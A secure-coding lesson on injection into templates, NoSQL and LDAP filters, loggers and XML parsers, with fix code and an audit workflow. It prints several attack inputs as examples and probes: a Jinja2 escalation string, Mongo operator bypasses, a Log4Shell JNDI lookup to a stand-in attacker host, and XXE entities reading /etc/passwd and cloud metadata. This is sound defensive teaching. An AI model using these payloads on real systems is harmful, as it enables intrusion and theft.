# L07 — The Long Tail of Interpreters: Templates, Logs, and Structured Queries

## Intuition

Every team eventually learns to fear two interpreters: the SQL database and the shell. They parameterize queries, they stop shelling out with string concatenation, and they call the injection problem solved. It isn't. An interpreter is any component that takes a string (or a string-shaped structure) and turns part of it into instructions rather than data — and once you go looking, most non-trivial stacks have five or six of these hiding in plain sight, none of which look like "a database" or "a shell command."

A template engine is an interpreter: `{{ user_input }}` is data, but `render(user_input)` — where `user_input` becomes the *template itself* — is a program you just let a stranger write. A MongoDB filter is an interpreter: it looks like inert JSON, but keys like `$where`, `$regex`, and `$ne` are operators in a query language, and if an attacker controls which keys appear, they control the query's logic, not just its values. A log line is an interpreter's input twice over — once for the log parser that later re-tokenizes it, and once for any formatting library that expands lookups inside the message text before it's ever written to disk (this is exactly how Log4Shell became a remote-code-execution bug: the "interpreter" was the *logger*). An XML parser is an interpreter of markup that, unless told otherwise, will happily fetch external files or network resources on the attacker's behalf just because a `<!DOCTYPE>` told it to.

The pattern from every earlier lesson in this guide — find the sink, learn its grammar, keep data out of the syntax channel, validate on the way in — doesn't stop applying once you've handled SQL and shell. It generalizes. This lesson is partly a technique lesson (SSTI, operator injection, log forging, XXE) and partly an inventory discipline: the actual failure mode here is usually not "we didn't know how to fix it," it's "nobody thought to ask if this was an interpreter at all."

There's a structural reason this category stays under-covered: most injection checklists (including the OWASP Top 10's own "Injection" category) treat SQL and command injection as the headline examples and fold everything else into a single bullet point, if it's mentioned at all. A team that works down a standard checklist top-to-bottom and stops when the obvious items are green will walk right past a live SSTI hole, because the checklist never forced them to ask "what else in this codebase compiles a string into a program." The fix for that gap is procedural, not technical: build the inventory explicitly, on purpose, as its own exercise — which is exactly what the artifact at the end of this lesson does.

## What's actually happening

**Server-side template injection (SSTI).** Template engines exist on a spectrum from *logic-full* to *logic-less*. Logic-full engines — Jinja2, Freemarker, Velocity, Twig, ERB, Pug/EJS with raw interpolation — let a template express arbitrary expressions, sometimes with access to the full language runtime through object introspection. Logic-less or sandboxed engines — Mustache, Jinja2's `SandboxedEnvironment`, Handlebars with escaping on — restrict what a template can *do*, but a sandbox is a compensating control on top of a logic-full engine, not a structural fix, and sandbox escapes are a recurring CVE category (Jinja2's sandbox has had several).

SSTI happens specifically when **user input becomes the template source**, not when user input is *passed into* a fixed template as a variable. That distinction matters:

```python
# SAFE (variable substitution into a fixed template — an output-encoding problem, not SSTI)
render_template("welcome.html", name=user_supplied_name)

# VULNERABLE (user input becomes template syntax — SSTI)
render_template_string(f"Welcome, {user_supplied_name}!")
```

If `user_supplied_name` is `{{7*7}}`, the safe path prints the literal string `{{7*7}}`. The vulnerable path prints `49` — and once an attacker can get arbitrary expression evaluation in Jinja2, the well-known escalation walks Python's object graph to reach `os.system`:

```
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

...enumerates loaded classes until one exposes a way to run a subprocess. This is not a Python-only problem — Freemarker, Velocity, Twig, and ERB all have documented RCE-via-SSTI chains. A "customize your email subject line" or "custom report header" feature that builds the template string from user input is the single most common real-world SSTI entry point, because it looks like ordinary string formatting, not "executing a template."

The fix is not "sandbox it harder" — it's to structurally remove the path where user input ever reaches a template-compile call:

```python
# FIX: user data never becomes template source; it's always a value
TEMPLATE = "Welcome, {{ name }}!"   # fixed at deploy time, reviewed like code
render_template_string(TEMPLATE, name=user_supplied_name)
```

```mermaid
flowchart TD
    A["User input reaches a render call"] --> B{"Does input become<br/>the template source itself?"}
    B -->|"No, input is a variable"| C["render_template(file, name=input)"]
    C --> D["Fixed template compiled once,<br/>input substituted as escaped data"]
    B -->|"Yes, input is compiled as a template"| E["render_template_string(input)"]
    E --> F["Input parsed as template syntax"]
    F --> G["Attacker expression evaluates,<br/>can escalate to RCE"]
```

*Whether user input lands as a variable or as the template source itself is what separates safe substitution from SSTI.*

Two related variants worth naming even though they're outside this lesson's four headline topics: **expression language injection** in the Java world (OGNL in Struts2 — CVE-2017-5638 — or SpEL in Spring) is SSTI's cousin, where a framework evaluates an EL expression built from request data instead of a template per se; and **client-side template injection (CSTI)** happens when an Angular/Vue template string is built from user input in the browser, giving script execution inside the framework's own expression syntax rather than raw HTML — a variant worth checking for if the frontend does any dynamic template compilation (e.g., `$compile` in AngularJS) on user-supplied strings.

**NoSQL / structured-query operator injection.** Because MongoDB queries are objects (BSON), not concatenated strings, teams often assume "we're not vulnerable to injection, we use Mongo." But if a JSON request body is deserialized directly into a filter object without restricting which keys are allowed, the attacker controls operators, not just values:

```js
// Client sends: { "username": "admin", "password": { "$ne": null } }
db.users.findOne({ username: req.body.username, password: req.body.password });
// Matches the admin user as long as password isn't literally null — auth bypass
```

`$where` is worse — it accepts a raw JavaScript expression evaluated server-side, giving an attacker a scripting sink inside your database engine. The same shape shows up in LDAP filters built by string concatenation (`(&(uid=` + input + `)(pw=` + pass + `))`, where `*)(uid=*))(|(uid=*` rewrites the filter's boolean structure) and in XPath queries built the same way. It also shows up in search-engine query DSLs: Elasticsearch's `query_string` and `script` query types accept a mini-language and, in older or misconfigured deployments, Groovy/Painless script execution — passing a raw user string into `query_string` lets an attacker use Lucene query syntax (field boosts, wildcards, ranges) to bypass intended filters, and passing user input into a `script` field is directly analogous to `$where`. GraphQL APIs that accept a raw "filter" or "where" input object and forward it unchanged to an ORM's query builder have the identical shape: the schema *looks* typed, but if the resolver doesn't restrict which operators are legal per field, the type system isn't doing any enforcement.

The generalizing lesson: a query interface being "structured" (JSON, an object, a DSL, a typed GraphQL input) doesn't make it safe from injection — it only changes what the attacker has to control. If they control keys/operators instead of string fragments, it's the same vulnerability class wearing a different syntax. The structural fix looks the same everywhere: allowlist the field names and operators the caller is permitted to use, and reject anything else outright rather than trying to blocklist dangerous operators.

```js
// FIX: allowlist fields and operators explicitly; never spread the request body into a query
const ALLOWED_FIELDS = ["email", "createdAt"];
function buildFilter(body) {
  const filter = {};
  for (const key of ALLOWED_FIELDS) {
    if (typeof body[key] === "string" || typeof body[key] === "number") {
      filter[key] = body[key];   // scalar only — rejects { "$ne": null }, arrays, nested objects
    }
  }
  return filter;
}
db.users.findOne(buildFilter(req.body));
```

**Log injection / log forging.** Any user-controlled string written into a log without neutralizing line-breaking and control characters can forge log entries. If a login handler logs `f"Failed login for user={username}"` and `username` is `admin\n2024-01-01T00:00:00Z INFO  User admin authenticated successfully`, the resulting log stream contains a fabricated success line an incident responder may take at face value. This is CRLF injection applied to the logging sink instead of an HTTP header. JSON-structured logging reduces but does not eliminate the risk (a log *viewer* that renders a field as HTML is a stored-XSS sink; a downstream log *parser* that isn't strictly JSON everywhere in the pipeline can still be confused).

The canonical, industry-defining example of a *log formatter itself* being a full interpreter is Log4Shell (CVE-2021-44228): Log4j's message-lookup syntax (`${jndi:ldap://attacker.example/x}`) was expanded even when it appeared inside attacker-controlled *content* being logged — a request header, a username, a chat message — with no attacker access to application code required. The mere act of logging a string triggered a remote class load and RCE. The lesson generalizes past Java: any logging or templating library that supports interpolation/lookup syntax over message content is a live interpreter, and "we're just writing it to a log file" is not a safety argument.

```mermaid
sequenceDiagram
    participant Attacker
    participant App as Application
    participant Logger as Log4j formatter
    participant LDAP as Attacker LDAP server
    Attacker->>App: Send header containing ${jndi:ldap://attacker.example/x}
    App->>Logger: logger.info(header value)
    Logger->>Logger: Expand lookup syntax found in message content
    Logger->>LDAP: Fetch remote class via JNDI
    LDAP-->>Logger: Malicious class definition
    Logger->>App: Load and execute class, RCE
```

*The formatter resolves the lookup at write time, so the string never needs to be read or displayed for code to run.*

Both variants share the same fix shape: strip or escape control characters before a string enters the log call, and disable the logger's own interpolation feature regardless of whether you think you're using it.

```python
# FIX: neutralize CRLF (and other control chars) before the value ever reaches the logger
safe_username = username.replace("\r", "").replace("\n", "")
logger.info("Failed login for user=%s", safe_username)
```

```xml
<!-- FIX: log4j2.xml — belt-and-suspenders even on a patched version -->
<Configuration>
  <Properties>
    <Property name="log4j2.formatMsgNoLookups">true</Property>
  </Properties>
  ...
</Configuration>
```

**XML external entities (XXE).** XML parsers, in many languages' default configurations, resolve `<!DOCTYPE>` declarations and process external entities as part of parsing — before your application code ever sees the "data":

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<foo>&xxe;</foo>
```

A parser with external entities enabled substitutes the file's contents into `&xxe;`, and if that parsed document (or an error containing it) is ever reflected back, the attacker has arbitrary local file disclosure. `SYSTEM "http://169.254.169.254/latest/meta-data/"` turns the same primitive into SSRF against a cloud metadata endpoint. A crafted entity that expands into itself recursively ("billion laughs") is a denial-of-service. The trap is that XML shows up in places nobody labels "an XML feature": SOAP clients, RSS/Atom ingestion, SVG image uploads (SVG is XML), SAML assertions, and Office documents — `.docx`/`.xlsx`/`.pptx`/`.odt` are all ZIP archives full of XML, so a "parse the uploaded spreadsheet" feature is an XML parsing feature whether anyone thought of it that way or not.

```mermaid
sequenceDiagram
    participant Attacker
    participant App as Application
    participant Parser as XML parser
    participant FS as Local filesystem
    Attacker->>App: Upload XML with DOCTYPE SYSTEM file entity
    App->>Parser: parse(untrusted_file)
    Parser->>FS: Resolve external entity, read file:///etc/passwd
    FS-->>Parser: File contents
    Parser-->>App: Parsed document containing file contents
    App-->>Attacker: Response reflects parsed document
```

*The parser fetches the file during parsing itself, before any application code ever inspects the "data".*

The fix is a parser-configuration change, applied at every construction site, not a content sanitizer:

```python
# FIX (Python, lxml) — disable DTD/entity resolution explicitly
from lxml import etree
parser = etree.XMLParser(resolve_entities=False, no_network=True, dtd_validation=False)
tree = etree.parse(untrusted_file, parser)
# Simpler alternative: use the `defusedxml` package, which hard-codes safe defaults
```

```java
// FIX (Java) — disable the features that enable external entities and DTDs
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
```

Note the Java case in particular: the safe configuration is roughly five feature flags, all of which default to *insecure* in the stock `DocumentBuilderFactory` — this is exactly the kind of "safe by construction" gap that L10's platform-wide default exists to close, because expecting every call site to remember five flags is not a plan.

All four of these are the same shape as the SQL and shell examples earlier in this guide: a value crosses from *data* into *structure/control* because the interpreter's grammar wasn't respected at the boundary. The fix is the same discipline every time — find the interpreter, learn what in its grammar is syntax versus data, and keep user input on the data channel only.

## The workflow

1. **Enumerate every interpreter in the stack.** Don't start from "what databases do we have." Start from: every place a string gets rendered, compiled, queried, or formatted. This is a grep exercise before it's a design exercise — walk it per ecosystem:
   - **Python:** `render_template_string`, `Template(`, `Environment(`, `.format(` on anything reaching a template call, `db.command`, `$where`, `etree.parse`, `lxml`, `xml.etree`, `logging.Formatter`.
   - **Node/JS:** `ejs.render`, `pug.render`, `Handlebars.compile`, `.find(req.body`, `.whereRaw(`, `$where`, `DOMParser`, `libxmljs`, `xml2js`.
   - **Java:** `Velocity.evaluate`, `Configuration.getTemplate`, OGNL/SpEL usages (`ExpressionParser`, `OgnlContext`), `DocumentBuilderFactory`, `SAXParserFactory`, `XMLInputFactory`, `log4j2.xml`/`logback.xml`.
   - **Go:** `template.New(...).Parse(userInput)` (note Go's `html/template` auto-escapes values but not template *source*), `bson.M{}` built from request bodies, `xml.NewDecoder`.
   - **Any stack:** the logging library's own config file, checked for a lookup/interpolation feature (`%X`, `${...}`, MDC expansion) and whether it's disabled.
   
   Grep for ORM/ODM escape hatches (`$where`, `.raw(`, `.whereRaw(`); grep for XML parsing (`XMLParser`, `DocumentBuilder`, `libxml`, any `.docx`/`.xlsx`/SVG upload path); grep for the logging library's config and check whether it supports interpolation over message content.
2. **Classify each hit**: does user input ever become part of the *structure* (template source, filter keys/operators, XML markup, log-format lookup syntax) — or is it strictly a leaf *value* substituted into a fixed structure? Only the former is this lesson's injection class; the latter is an output-encoding concern already covered by L05.
3. **Check the engine's mode.** Template engine: logic-full or sandboxed — and if sandboxed, treat the sandbox as defense in depth, not the reason user strings are allowed to become template source. XML parser: are DTD processing and external entities on or off by default for this specific library version (this varies by language and even by which convenience wrapper you call)? Logger: does the formatter expand any lookup/interpolation syntax found inside the message body itself, independent of the format string you wrote?
4. **Apply the matching structural control** (table below), preferring "the vulnerability class is impossible by construction" over "we sanitize it." Concretely: for templates, that means the fix is *removing the code path* that renders a dynamic string, not adding a blocklist of dangerous template syntax to strip first — blocklists against a Turing-complete-ish expression language are a losing game, the same way they are against SQL. For query builders, it means an explicit allowlist of field names and value types the caller may supply, enforced before the object ever reaches the query call, not a denylist of "dangerous" operator names (new operators get added to databases over time; your denylist won't keep up). For XML, it means a parser-factory configuration change applied everywhere a parser is constructed, ideally wrapped in a single internal helper function so there's exactly one place to get it right. For logging, it means neutralizing control characters in a wrapper around the logging call (or a dedicated encoder), plus a library-level config flag disabling any built-in lookup expansion, so an individual `logger.info()` call site can't opt back into the vulnerable behavior by accident.
5. **Verify** with a real probe per interpreter type, not just a read of the code:
   - Template: submit `{{7*7}}` (or the engine's equivalent) into any field that flows into a render call; it must come back literal, not `49`.
   - Query: submit `{"$ne": null}` or `{"$gt": ""}` as a field value where a scalar is expected; the request must be rejected by an allowlist, not silently accepted.
   - XML: feed the parser a DOCTYPE with a `SYSTEM` file entity; it must throw/reject, not resolve.
   - Log: submit a value containing a literal newline plus a fake log line; the persisted entry must be single-line/escaped, not two log lines.
6. Record the result — pass, fail, or "needs fix" — in the audit artifact below.

| Interpreter | Injection technique | Structural fix | Verification probe |
|---|---|---|---|
| Template engine (logic-full) | SSTI via user string becoming template source | Never call `render_template_string`/equivalent with user input; render a fixed template file and pass user data only as a variable | Submit `{{7*7}}`; must render literally |
| Template engine (any) | Escaping disabled/raw-output helper misused | Keep auto-escaping on; forbid `\| safe` / `{% autoescape false %}` on user-derived values (see L05) | Diff rendered output for `<`/`>` on injected markup |
| NoSQL query builder | Operator injection (`$ne`, `$gt`, `$where`, `$regex`) via raw JSON→filter | Allowlist permitted field names *and* reject non-scalar values where a scalar is expected; disable `$where`/server-side JS execution | Submit `{"$ne": null}` as a scalar field; must be rejected |
| LDAP / XPath filter | Filter-string injection via concatenation | Use the platform's parameterized filter API (e.g. `LdapName`/escaped filter builders) instead of string concatenation | Submit `*)(uid=*` in a filter input field; must not alter result set |
| Search engine query DSL (Elasticsearch/Solr) | `query_string`/`script` field accepting raw user input | Use structured query clauses (`term`, `match`) with the user value as a leaf, not `query_string`; disable dynamic scripting or restrict script fields entirely | Submit Lucene wildcard/range syntax as a plain search term; must be treated as a literal phrase |
| Log formatter/logger | Log forging (CRLF), or lookup-syntax expansion (Log4Shell-class) | Escape/strip control characters before logging user input; disable message-lookup substitution in the logging library config | Log a value containing `\n`; confirm single log entry, no lookup expansion |
| XML parser | XXE (file read, SSRF, entity-expansion DoS) | Disable DTD processing and external entity resolution at the parser/library level, globally | Feed a `SYSTEM` file entity payload; parser must reject it |

## Produce the artifact

The deliverable is a **stack-wide interpreter audit**: one row per interpreter instance found in step 1 of the workflow, not per interpreter *type*. A codebase with three separate places that construct XML parsers needs three rows, because a fix in one place doesn't fix the others.

```markdown
# Interpreter Audit — <service/repo name>

| # | Interpreter | Where used (file/service) | Input source | Current posture | Required fix | Verification probe | Owner |
|---|---|---|---|---|---|---|---|
| 1 | Jinja2 (logic-full) | notifications/email.py:send_custom_subject() | User-set "email subject" field | VULNERABLE — render_template_string(user_subject) | Switch to fixed template + subject as escaped variable | Submit `{{7*7}}` as subject; must render literally | @notifications-team |
| 2 | MongoDB filter | api/search.py:build_filter() | Raw JSON search body from client | VULNERABLE — request body spread directly into query() | Allowlist field names; reject dict/array values for scalar fields; disable $where | Submit `{"$ne": null}` for `email` field | @search-team |
| 3 | log4j2 (Log4Shell-era config) | services/*/log4j2.xml | Any logged request header/field | NEEDS REVIEW — pinned version, lookups not explicitly disabled | Upgrade to patched version; set `log4j2.formatMsgNoLookups=true` regardless | Log a header containing `${jndi:...}`; confirm no lookup attempt | @platform-security |
| 4 | libxml2 (via python-lxml) | ingest/invoice_parser.py:parse() | Uploaded invoice XML | SAFE — resolve_entities=False, no_network=True confirmed in parser config | None — keep as regression test | XXE file-read payload rejected (covered by test_invoice_parser_xxe) | @billing-team |
| 5 | SVG upload → image pipeline | media/svg_sanitizer.py | User-uploaded SVG (XML) | VULNERABLE — parsed with default ElementTree, DOCTYPE not stripped | Reject any SVG containing DOCTYPE, or parse with defusedxml | XXE file-read payload against upload endpoint | @media-team |
```

Every row needs a posture (SAFE / VULNERABLE / NEEDS REVIEW), because "we haven't checked" is a distinct and honest state from "we checked and it's fine" — collapsing them is how known-unknowns quietly become forgotten. Ship the audit as a tracked doc (or a set of tickets, one per non-SAFE row) so it doesn't evaporate the day after the audit is run — see L09 for turning each VULNERABLE row into a permanent exploit-then-fix regression test, not just a one-time check.

Triage the rows by reachability and blast radius, not by how interesting the bug is. A row where the input source is "internal admin tool, requires an already-authenticated admin" is real but lower priority than one where the input source is "unauthenticated public form field." A row where the fix is RCE-class (SSTI, `$where`, XXE-with-file-read) always outranks one that's confined to log-line forgery, even if the log-forgery row was found first. If the audit surfaces more non-SAFE rows than can be fixed immediately, fix in this order: unauthenticated + RCE-class first, authenticated + RCE-class second, anything with a working public exploit probe third, everything else after.

## Pitfalls

- **"It's not SQL, so it's not injection."** The most common real-world gap: teams that diligently parameterize SQL and avoid shell string-building never ask whether their templating layer, their search filter, or their logging config has the same shape. This lesson's audit exists specifically because the gap is a blind spot, not a hard technical problem.
- **Trusting the sandbox.** A `SandboxedEnvironment` or "safe mode" flag reduces blast radius; it does not make rendering a user string as a template source acceptable. Sandbox escapes are a recurring, patched-and-reappearing CVE category — treat sandboxing as defense in depth (L08), never as the reason SSTI-shaped code ships.
- **Confusing "user data as a template variable" with "user data as template source."** `render("hello.html", name=input)` is an output-encoding question (L05), not SSTI. `render_template_string(f"Hi {input}")` is SSTI. Mixing these up in review either causes false alarms or, worse, waves through the real bug because "we already checked the templates."
- **"We use an ORM/ODM so we're safe from injection."** Mongoose, Sequelize, and similar libraries still expose raw-filter or raw-query escape hatches, and a JSON body cast straight into `.find(req.body)` bypasses the ORM's safety entirely — the ORM was never in the request's path.
- **No allowlist on query filter keys.** Accepting arbitrary JSON as a filter object without restricting which field names and operators are legal is the NoSQL equivalent of building a SQL string by concatenation; the fact that it's valid JSON says nothing about whether it's a *safe* query.
- **Fixing XXE in one parser instantiation and missing the others.** DTD/external-entity settings are per-parser-instance in most libraries. A SAML library, an SVG handler, and a docx exporter can each construct their own parser; disabling XXE in the invoice parser does nothing for the other three. This needs a platform-wide default (L10), not a spot fix.
- **Assuming structured (JSON) logging is immune to log injection.** It resists naive newline-splitting, but a field that a log *viewer* renders as raw HTML is a stored-XSS sink, and a pipeline stage that isn't strictly JSON end-to-end can still be confused by an attacker-controlled string.
- **Treating logging as passive.** Log4Shell's lesson is that a logging call can execute attacker-controlled code without the log ever being read by a human — the formatter did the damage at write time. "We only log it, we don't display it" is not a safety argument if the logging library itself interprets lookup syntax.
- **Forgetting Office and image formats are XML.** "We don't accept XML uploads" is often false the moment `.docx`, `.xlsx`, `.pptx`, `.odt`, or `.svg` uploads exist — those are XML-in-a-ZIP or literal XML, and each needs the same XXE-hardened parser configuration as an explicit `<xml>` endpoint.
- **Auditing only the interpreter someone remembered.** A pentest or security review that checks SQL and shell and stops there will pass a codebase that still has an open SSTI or XXE hole, because nobody enumerated the long tail. The artifact in this lesson is the countermeasure to that specific failure mode.
- **Ignoring expression-language injection because "it's not a template."** Struts2's OGNL evaluation (CVE-2017-5638, the Equifax breach) and Spring's SpEL evaluation are not templating engines in the traditional sense, but they evaluate attacker-influenced expressions the same way a logic-full template does. If a framework has an "expression language" feature, audit it under this lesson, not skip it because it doesn't say "template" anywhere in its name.
- **Skipping the frontend because SSTI is "a server thing."** Client-side template injection (CSTI) in Angular/Vue/Handlebars-in-the-browser produces script execution through the framework's expression syntax rather than raw HTML injection, which means a standard HTML-escaping review can miss it entirely — it needs its own probe (`{{constructor.constructor('alert(1)')()}}` for AngularJS-style expression sinks), not just an XSS checklist.
- **Believing "we validated the XML against a schema" is an XXE fix.** XML Schema (XSD) validation happens *after* the parser has already resolved DTDs and entities during parsing — schema validation constrains structure, it does not prevent the entity resolution that already occurred. Disabling DTD processing is the only fix; schema validation is an unrelated, later step.

## Terms used

- **SSTI (server-side template injection)** — user input becomes part of a template's source rather than a value substituted into it, allowing expression evaluation and often RCE.
- **Logic-full template engine** — a templating language (Jinja2, Freemarker, Velocity, ERB) that permits arbitrary expressions and, in some cases, access to the host language's object graph.
- **Logic-less / sandboxed template engine** — an engine (Mustache) or restricted-execution mode (Jinja2 `SandboxedEnvironment`) that limits what a template can express; a compensating control, not a structural guarantee.
- **Sandbox escape** — a technique that breaks out of a restricted execution environment (e.g., a template sandbox) back to full expression/code evaluation.
- **NoSQL / structured-query operator injection** — supplying query operators (`$ne`, `$gt`, `$where`, `$regex`) instead of, or alongside, expected scalar values because the query object was built from unvalidated user input.
- **`$where`** — a MongoDB operator that evaluates an arbitrary JavaScript expression server-side; a scripting sink inside the query layer.
- **LDAP injection / XPath injection** — filter-string manipulation in directory or XML-query languages built by concatenation rather than parameterized filter APIs.
- **Log injection / log forging** — inserting control characters (notably CRLF) or crafted content into a logged value to fabricate or split log entries.
- **Log4Shell (CVE-2021-44228)** — a Log4j vulnerability where message-lookup syntax (`${jndi:...}`) embedded in *logged content* triggered remote class loading and RCE; the canonical example of a log formatter as a full interpreter.
- **XXE (XML external entity injection)** — an XML parser resolving a `DOCTYPE`-declared external entity, leading to local file disclosure, SSRF, or denial of service.
- **DTD (Document Type Definition)** — the XML construct that can declare custom entities, including ones that reference external files or URLs.
- **Billion laughs / entity expansion** — a DoS technique using nested entity references that expand exponentially in memory.
- **SSRF via XXE** — using an XML external entity pointing at an internal URL (e.g., cloud metadata service) to make the parser issue an internal network request on the attacker's behalf.
- **CSTI (client-side template injection)** — the browser-side analog of SSTI: user input becomes part of an Angular/Vue/similar framework's template expression syntax, yielding script execution through the framework's own evaluator rather than raw markup injection.
- **Expression language injection (OGNL / SpEL)** — evaluation of an attacker-influenced expression by a framework's expression-language engine (Struts2's OGNL, Spring's SpEL) outside a traditional templating context, but structurally identical to SSTI.
- **Query DSL injection (e.g., Elasticsearch `query_string`/`script`)** — passing unvalidated user input into a search engine's own query language or scripting field, letting the attacker control query logic or, in the `script` case, execute code server-side.

## Going deeper

- [[L01-one-string-many-destinations]] — the source/sink framing this lesson applies to a wider set of sinks.
- [[L04-parameterization-beyond-sql]] — the parameterization principle (structure/data separation) generalized here to templates, filters, and query DSLs.
- [[L05-context-aware-encoder]] — the boundary between "SSTI" (data becomes template structure) and "bad output encoding" (data is a variable, escaped wrong for its output context).
- [[L06-shell-and-filesystem-hardening]] — the argv-array/canonical-path pattern this lesson's "keep data out of the syntax channel" fixes mirror for templates and query builders.
- [[L08-compensating-controls-without-theater]] — why sandboxed template engines and WAF rules belong here, around a structural fix, not instead of one.
- [[L09-fuzzing-and-exploit-then-fix]] — turning each audit row's verification probe into a permanent regression test.
- [[L10-safe-path-by-default]] — making XXE-safe parser config and non-lookup logging the org-wide default instead of a per-call-site decision.
- `../owasp-top-10/_index.md` — SSTI, injection, and XXE all map to current OWASP Top 10 categories; use it to cross-reference severity and prevalence data.
- `../relational-databases/_index.md` — useful contrast: why parameterized SQL doesn't automatically generalize to NoSQL operator safety.
- `../express/_index.md` / `../nodejs/_index.md` — where Node's template engine (EJS/Pug/Handlebars) and Mongoose raw-filter escape hatches concretely live in a JS stack.
- `../api-design/_index.md` — designing query/filter API contracts (allowlisted fields and operators) so operator injection is rejected at the schema, not patched after the fact.
- `../code-review/_index.md` — what to grep for when reviewing a diff that touches templating, logging, or a query builder.
- `../cicd-pipelines/_index.md` / `../testing-in-ci/_index.md` — wiring the audit's verification probes into CI so a regression reintroducing SSTI/XXE fails the build.
- `../design-docs-adrs/_index.md` — recording the "why we disabled DTD processing everywhere" decision so it survives a library upgrade or a new hire re-enabling it "for convenience."
